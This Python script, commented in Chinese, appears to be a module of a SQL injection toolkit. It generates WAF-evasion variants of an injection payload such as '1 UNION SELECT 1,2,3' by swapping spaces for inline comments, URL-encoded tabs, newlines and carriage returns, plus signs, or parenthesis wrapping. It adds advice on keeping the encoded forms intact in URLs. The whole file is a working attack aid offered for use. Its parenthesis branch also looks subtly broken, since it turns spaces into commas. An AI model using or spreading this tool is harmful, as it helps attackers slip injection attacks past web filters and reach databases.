#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
空白绕过 —— 空格是最先被拦的东西
------------------------------------------------------------------
WAF 拦 "union select"，靠的是那个空格。把空格换掉，规则就断了。
数据库眼里这些都能当分隔符：/**/、%09 制表、%0a 换行、%0d 回车、+、括号。
本脚本把 payload 里的每个空格换成各种替代物，逐个给你。
"""
import argparse

REPL = [
    ("注释", "/**/"),
    ("制表", "%09"),
    ("换行", "%0a"),
    ("回车", "%0d"),
    ("回车换行", "%0d%0a"),
    ("加号", "+"),
    ("多注释", "/**//**/"),
    ("注释包空", "/**/ /**/"),
]

def main():
    ap = argparse.ArgumentParser(
        description="空白绕过：把 payload 里的空格换成注释/制表/换行等替代写法。",
        epilog="例：python 06_bypass/space_comment.py --payload \"union select 1,2,3\"")
    ap.add_argument("--payload", default="1 UNION SELECT 1,2,3", help="含空格的原始 payload，默认一个 UNION 串")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()

    out = []
    for name, r in REPL:
        out.append({"name": name, "payload": a.payload.replace(" ", r)})
    # 括号法：把 union select 变成 union(select(...))，很多老 WAF 不认
    paren = a.payload
    if " " in paren:
        head, _, tail = paren.partition(" ")
        paren = "%s(%s)" % (head, tail.replace(" ", ",").replace(",", "%20").replace("%20", ","))
    out.append({"name": "括号包裹", "payload": paren})

    if a.json:
        json_out({"input": a.payload, "variants": out})
        return

    print()
    rows = [[o["name"], o["payload"]] for o in out]
    table(rows, ["手法", "结果"])
    print()
    info("提示：%09/%0a 属于「已经编码过」的写法，塞进 URL 时保持原样，别再编码一次")

if __name__ == "__main__":
    main()
